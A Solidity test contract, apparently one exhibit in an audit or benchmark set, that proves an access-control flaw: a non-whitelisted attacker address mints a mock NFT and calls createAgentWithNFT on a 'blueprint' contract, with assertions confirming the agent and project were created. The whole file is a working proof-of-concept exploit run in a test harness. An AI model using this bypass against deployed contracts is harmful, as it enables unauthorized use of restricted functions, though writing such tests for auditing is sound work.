// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        MockERC721 nft = new MockERC721();

        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        bytes32 pid = keccak256("whitelist-bypass-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            proposal,
            address(0),
            serverURL,
            1
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent was not created for non-whitelisted attacker"
        );
        assertEq(blueprint.getLatestUserProjectID(attacker), pid, "project not assigned to attacker");
    }
}
